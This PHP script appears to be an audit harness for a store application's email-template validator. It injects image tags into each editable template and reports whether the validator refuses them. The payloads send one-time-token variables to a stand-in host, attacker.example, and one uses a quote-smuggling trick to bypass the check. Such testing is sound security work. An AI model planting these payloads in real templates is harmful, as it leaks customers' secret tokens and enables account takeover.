<?php
// php emailleak_all.php TREE : for every editable template with a one-time-token variable, does validate() accept the bypass?
chdir($argv[1]); require 'src/autoload.php';
Bootstrap::initStoreContext('/', '127.0.0.1'); I18n::setLocale('en');
foreach (EmailTemplates::templates() as $tpl) {
  if (in_array($tpl, EmailTemplates::LOCKED_TEMPLATES, true)) continue;
  $allowed = EmailTemplates::allowedVariables($tpl);
  $src = EmailTemplates::fileSource($tpl, 'en');
  foreach (array_intersect(EmailTemplates::SECRET_VARIABLES, $allowed) as $var) {
    if ($var === 'url') continue; // row field of {{#each download_links}}
    $plain = $src['html'] . '<img src="https://attacker.example/c?t={{' . $var . '}}">';
    $bypass = $src['html'] . '<img src="https://attacker.example/c?x= href=\'{{' . $var . '}}\'" alt="">';
    $a = EmailTemplates::validate($tpl, (string)$src['subject'], $plain, (string)($src['text'] ?? ''));
    $b = EmailTemplates::validate($tpl, (string)$src['subject'], $bypass, (string)($src['text'] ?? ''));
    printf("%-28s %-22s plain:%-8s bypass:%s\n", $tpl, $var, $a ? 'refused' : 'ACCEPTED', $b ? 'refused (' . implode('|', $b) . ')' : 'ACCEPTED');
  }
}
